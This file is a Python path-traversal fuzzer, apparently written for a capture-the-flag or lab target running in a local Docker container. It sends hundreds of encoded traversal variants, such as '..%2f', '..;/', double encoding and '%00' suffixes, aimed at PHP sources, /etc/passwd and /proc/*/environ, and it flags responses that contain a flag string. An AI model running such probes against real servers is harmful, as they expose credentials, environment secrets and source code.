#!/usr/bin/env python3
from __future__ import annotations

import json
import os
import subprocess
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path


ROOT = Path(__file__).resolve().parent
BASE = f"http://127.0.0.1:{os.environ.get('APP_PORT', '28080')}"
CONTAINER = "xdd-codex08-local"


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


OPENER = urllib.request.build_opener(NoRedirect)


def run(cmd: list[str], **kwargs) -> subprocess.CompletedProcess[str]:
    env = dict(os.environ)
    env.setdefault("DOCKER_HOST", f"unix://{Path.home()}/.colima/default/docker.sock")
    return subprocess.run(cmd, text=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, env=env, **kwargs)


def ensure_stack() -> None:
    ps = run(["docker", "ps", "--filter", f"name=^{CONTAINER}$", "--format", "{{.Names}}"], timeout=10)
    if CONTAINER in ps.stdout.splitlines():
        return
    env = dict(os.environ)
    env["APP_PORT"] = os.environ.get("APP_PORT", "28080")
    env["REVIEW_PORT"] = os.environ.get("REVIEW_PORT", "28081")
    env.setdefault("DOCKER_HOST", f"unix://{Path.home()}/.colima/default/docker.sock")
    p = subprocess.run(["bash", str(ROOT / "02_build_run_local_stack.sh")], cwd=ROOT, text=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, env=env, timeout=180)
    if p.returncode != 0:
        raise RuntimeError(f"stack failed\n{p.stdout[-4000:]}\n{p.stderr[-4000:]}")


def req(path: str) -> dict[str, object]:
    request = urllib.request.Request(BASE + path, headers={"User-Agent": "codex49-pathnorm"})
    try:
        with OPENER.open(request, timeout=8) as res:
            status = res.status
            headers = dict(res.headers)
            body = res.read(200_000)
    except urllib.error.HTTPError as exc:
        status = exc.code
        headers = dict(exc.headers)
        body = exc.read(200_000)
    except Exception as exc:
        return {"path": path, "error": repr(exc)}
    text = body.decode("utf-8", "replace")
    needles = ["<?php", "PRIVATE_RECEIPT", "NHNC{", "folio_frame", "ArchiveHTTP", "FolioReview", "sample_receipt"]
    return {
        "path": path,
        "status": status,
        "content_type": headers.get("Content-Type", ""),
        "length": len(body),
        "needle_hits": [n for n in needles if n in text],
        "head": text[:200],
    }


def paths() -> list[str]:
    targets = [
        "var/www/html/src/common.php",
        "var/www/html/public/view.php",
        "var/www/html/public/draft.php",
        "var/www/html/public/drop.php",
        "opt/private_service/service.py",
        "opt/reviewer/server.py",
        "proc/self/environ",
        "proc/1/environ",
        "etc/passwd",
    ]
    prefixes = [
        "/",
        "/assets/",
        "/assets/app.css/",
        "/view.php/",
        "/view.php/.;/",
        "/drop.php/",
        "/index.php/",
    ]
    traversals = [
        "../" * 6,
        "..%2f" * 6,
        "%2e%2e/" * 6,
        "%2e%2e%2f" * 6,
        "..%252f" * 6,
        ".%2e/" * 6,
        "%2e./" * 6,
        "..;/" * 6,
        "%2e%2e;/" * 6,
    ]
    suffixes = ["", "%00", "?", "?.css", "/.", "/..;/"]
    out: list[str] = []
    for pre in prefixes:
        for trav in traversals:
            for target in targets:
                for suffix in suffixes:
                    out.append(pre + trav + target + suffix)
    # Add direct encoded absolute-path forms and double-slash variants.
    for target in targets:
        enc = urllib.parse.quote("/" + target, safe="")
        out.extend([
            "/" + enc,
            "/.%2f" + enc,
            "//" + target,
            "/%2f" + target,
            "/%252f" + target,
        ])
    # Keep runtime bounded but deterministic.
    seen = []
    used = set()
    for p in out:
        if p not in used:
            used.add(p)
            seen.append(p)
    return seen[:900]


def main() -> int:
    ensure_stack()
    results = [req(path) for path in paths()]
    interesting = [
        row for row in results
        if row.get("needle_hits") or (row.get("status") == 200 and row.get("length", 0) not in {0, 9})
    ]
    report = {
        "base": BASE,
        "tested": len(results),
        "interesting": interesting,
        "status_counts": {},
    }
    for row in results:
        key = str(row.get("status", "error"))
        report["status_counts"][key] = report["status_counts"].get(key, 0) + 1
    (ROOT / "49_apache_path_normalization_fuzzer.json").write_text(json.dumps(report, indent=2, sort_keys=True))
    lines = [
        "# apache path normalization fuzzer",
        f"base={BASE}",
        f"tested={len(results)}",
        "status_counts=" + json.dumps(report["status_counts"], sort_keys=True),
        f"interesting_count={len(interesting)}",
    ]
    for row in interesting[:40]:
        lines.append(f"{row.get('status')} {row.get('path')} hits={row.get('needle_hits')} len={row.get('length')} head={row.get('head')!r}")
    (ROOT / "49_apache_path_normalization_fuzzer.out").write_text("\n".join(lines) + "\n")
    print("\n".join(lines))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
